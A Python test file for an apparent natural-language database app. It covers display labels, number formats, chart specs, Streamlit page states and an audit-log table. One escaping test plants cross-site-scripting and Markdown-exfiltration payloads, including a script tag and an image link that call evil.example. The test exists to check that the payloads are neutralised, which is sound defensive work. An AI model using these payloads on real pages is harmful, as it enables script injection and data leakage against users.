"""How answers are shown: labels, figures, charts and the page's main states."""

import datetime
import re
import sys
from decimal import Decimal
from pathlib import Path

import numpy as np
import pandas as pd
import pytest

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from askdb.display import PROVENANCE, SERIES, audit_table, chart_of, figure_of, label_of  # noqa: E402


def test_column_names_become_labels_a_person_would_write():
    assert [label_of(c) for c in ("repeat_rate_pct", "order_month", "revenue", "buying_customers", "Group", "share_percent", "")] == [
        "Repeat rate", "Order month", "Revenue", "Buying customers", "Group", "Share", "",
    ]


@pytest.mark.parametrize(
    "value, column, shown",
    [
        (99.05, "repeat_rate_pct", "99.05%"),
        (1975, "repeat_customers", "1,975"),
        (np.int64(1994), "buying_customers", "1,994"),  # what a data frame hands back
        (np.float64(888.73), "median_revenue", "888.73"),
        (Decimal("1132864.06"), "revenue", "1,132,864.06"),
        (12.0, "orders", "12"),
        (2025, "order_year", "2025"),  # a year or an identifier is a name, not a quantity
        (104233, "customer_id", "104233"),
        (2025, "orders", "2,025"),
        (50, "share_pct", "50.00%"),
        (None, "anything", "–"),
        ("Web", "channel", "Web"),
        (True, "flag", "True"),
        (datetime.date(2025, 1, 1), "order_month", "2025-01-01"),
    ],
)
def test_figures_are_written_for_reading(value, column, shown):
    assert figure_of(value, column) == shown


def marks(chart):
    spec = chart.to_dict()
    layers = spec.get("layer", [spec])
    return spec, [layer["mark"]["type"] if isinstance(layer["mark"], dict) else layer["mark"] for layer in layers], layers


def test_a_line_over_months_names_its_last_value_and_nothing_else():
    frame = pd.DataFrame({"order_month": [datetime.date(2025, m, 1) for m in range(1, 13)], "revenue": [Decimal(1_000_000 + m * 70_000) for m in range(12)]})
    spec, kinds, layers = marks(chart_of(frame, {"type": "line", "x": "order_month", "y": "revenue"}))
    assert kinds == ["line", "point", "point", "text"]  # the line, hover targets, the end dot, its label
    line = layers[0]
    assert line["mark"]["color"] == SERIES == PROVENANCE["governed"] and line["mark"]["strokeWidth"] == 2
    assert line["encoding"]["x"]["type"] == "temporal" and line["encoding"]["x"]["axis"]["format"] == "%b"
    assert line["encoding"]["y"]["scale"]["zero"] is True  # an honest baseline
    last = chart_of(frame, {"type": "line", "x": "order_month", "y": "revenue"}).layer[3].data
    assert len(last) == 1 and float(last["revenue"].iloc[0]) == 1_770_000  # one label, on the final point
    two_years = pd.DataFrame({"order_month": pd.date_range("2024-01-01", periods=24, freq="MS"), "revenue": range(24)})
    assert marks(chart_of(two_years, {"type": "line", "x": "order_month", "y": "revenue"}))[2][0]["encoding"]["x"]["axis"]["format"] == "%b %Y"


def test_a_few_categories_are_bars_that_carry_their_own_numbers():
    frame = pd.DataFrame({"channel": ["Marketplace", "Web", "Mobile App"], "revenue": ["2531902.09", "12905135.75", "8494426.06"]})  # text is coerced
    spec, kinds, layers = marks(chart_of(frame, {"type": "bar", "x": "channel", "y": "revenue"}))
    assert kinds == ["bar", "text"]
    bars = layers[0]
    assert bars["encoding"]["y"]["sort"] == "-x" and bars["encoding"]["x"]["axis"] is None  # largest first, no axis needed
    assert bars["mark"]["size"] <= 24 and bars["mark"]["color"] == SERIES
    assert bars["mark"]["cornerRadiusTopRight"] == 4 and "cornerRadiusTopLeft" not in bars["mark"]  # rounded at the data end only
    assert layers[1]["mark"]["color"] != SERIES  # values wear the text colour, not the series colour


def test_dates_or_many_categories_become_columns():
    months = pd.DataFrame({"order_month": [datetime.date(2025, m, 1) for m in range(1, 13)], "orders": range(12)})
    assert marks(chart_of(months, {"type": "bar", "x": "order_month", "y": "orders"}))[1] == ["bar"]
    many = pd.DataFrame({"product": [f"Item {n:02d}" for n in range(40)], "revenue": range(40)})
    spec, kinds, layers = marks(chart_of(many, {"type": "bar", "x": "product", "y": "revenue"}))
    assert kinds == ["bar"] and layers[0]["mark"]["size"] <= 24 and layers[0]["encoding"]["x"]["type"] == "nominal"


@pytest.fixture
def app(monkeypatch):
    import streamlit as st
    from streamlit.testing.v1 import AppTest

    for key in ("ANTHROPIC_API_KEY", "OPENAI_API_KEY", "DATABASE_URL"):
        monkeypatch.delenv(key, raising=False)
    monkeypatch.setenv("LLM_PROVIDER", "offline")
    st.cache_resource.clear()
    yield AppTest.from_file(str(ROOT / "app.py"), default_timeout=60).run()
    st.cache_resource.clear()


def labels(app):
    """The sample questions on the page (the sidebar's one button is not one of them)."""
    return [b.label for b in app.button if b.label != "New conversation"]


def test_an_empty_page_offers_questions_and_they_step_aside_for_the_answer(app):
    assert not app.exception and labels(app)[:2] == ["Show monthly revenue for 2025", "Which 5 products generated the most revenue?"]
    assert len(app.chat_message) == 0
    next(b for b in app.button if b.label == "Revenue by sales channel").click().run()
    assert not app.exception and len(app.chat_message) == 2 and labels(app) == []  # the page now belongs to the conversation
    next(b for b in app.sidebar.button if b.label == "New conversation").click().run()
    assert len(app.chat_message) == 0 and "Revenue by sales channel" in labels(app)


def test_a_table_answer_has_a_chart_and_readable_headers_and_one_row_becomes_figures(app):
    next(b for b in app.button if b.label == "Revenue by sales channel").click().run()
    assert len(app.get("vega_lite_chart")) == 1 and len(app.dataframe) == 1 and len(app.metric) == 0
    assert list(app.dataframe[0].value.columns) == ["channel", "revenue"]  # the data keeps its names; only the headers are prettified
    next(b for b in app.sidebar.button if b.label == "New conversation").click().run()
    next(b for b in app.button if b.label == "What is the repeat customer rate for 2025?").click().run()
    assert [m.label for m in app.metric] == ["Repeat rate", "Repeat customers", "Buying customers"]
    assert len(app.dataframe) == 0 and len(app.get("vega_lite_chart")) == 0


def audit_tables(app):
    return [h.proto.body for h in app.get("html") if h.proto.body.startswith("<table class='audit-log'>")]


def test_the_audit_log_has_the_page_to_itself(app):
    next(c for c in app.sidebar.checkbox if c.label == "Show audit log").check().run()
    assert not app.exception and len(audit_tables(app)) == 1 and labels(app) == []  # no sample questions under the log
    next(c for c in app.sidebar.checkbox if c.label == "Show audit log").uncheck().run()
    assert audit_tables(app) == [] and len(labels(app)) == 5


def test_what_people_typed_reaches_the_reviewer_as_text():
    """The reader of the log has more access than the writer of a question: nothing typed may become markup."""
    planted = [
        "![x](https://evil.example/?leak=1)",
        "<img src=x onerror=alert(1)>",
        "</td></tr></table><script>fetch('//evil.example')</script>",
        "[click](javascript:alert(1)) & \"quoted\" 'single'",
    ]
    entries = [{"at": "2026-12-24T15:31:58.123456+00:00", "user": text, "role": text, "outcome": text, "row_count": text, "question": text} for text in planted]
    table = audit_table(entries)
    tags = re.findall(r"<[^>]*>", table)
    allowed = {"<table class='audit-log'>", "</table>", "<thead>", "</thead>", "<tbody>", "</tbody>", "<tr>", "</tr>", "<th>", "<th class='rows'>", "</th>",
               "<td>", "<td class='at'>", "<td class='who'>", "<td class='outcome'>", "<td class='rows'>", "</td>", "<small>", "</small>", "<i class='other'>", "</i>"}
    assert set(tags) <= allowed and table.count("<tr>") == 1 + len(planted)  # only the table's own tags, and one row each
    assert "<script" not in table and "<img" not in table and "&lt;script&gt;" in table and "&lt;img" in table
    assert "![x](https://evil.example/?leak=1)" in table  # Markdown is not interpreted here, so it is shown as typed


def test_the_log_shows_time_to_the_second_and_marks_where_an_answer_came_from():
    table = audit_table([
        {"at": "2026-12-24T15:31:58.123456+00:00", "user": "ana@shop.example", "role": "analyst", "outcome": "verified", "row_count": 1, "question": "q"},
        {"at": "2026-12-24T15:31:20.000001+00:00", "user": "ana@shop.example", "role": "analyst", "outcome": "declined", "row_count": 0, "question": "q"},
        {"user": None, "outcome": None},  # a damaged entry still gets a row, not an error
    ])
    assert "<td class='at'>2026-12-24 15:31:58</td>" in table and "<i class='verified'></i>verified" in table
    assert "<i class='other'></i>declined" in table and "ana@shop.example<small>analyst</small>" in table
    assert table.count("<tr>") == 4 and "None" not in table


def test_the_summary_is_written_from_the_same_figures_the_table_shows():
    """The model is told to quote, not calculate; what it quotes must read like the table beside it."""
    from askdb import agent

    class Echo:
        def complete(self, system, prompt):
            self.system, self.prompt = system, prompt
            return "**Revenue** peaked in `January`."

    llm = Echo()
    rows = [(datetime.date(2025, 1, 1), 1132864.06, 2025, 12.5, None), (datetime.date(2025, 2, 1), Decimal("871118.00"), 2025, 3, "two\nlines")]
    summary = agent._summarize(llm, "q", ["order_month", "revenue", "order_year", "share_pct", "note"], rows)
    assert summary == "Revenue peaked in January."  # shown as plain text, so emphasis marks are dropped
    assert llm.prompt.splitlines()[-2:] == ["2025-01-01 | 1,132,864.06 | 2025 | 12.50% | None", "2025-02-01 | 871,118 | 2025 | 3.00% | two lines"]
    assert "Do not calculate new ones" in llm.system and "do not recite it" in llm.system
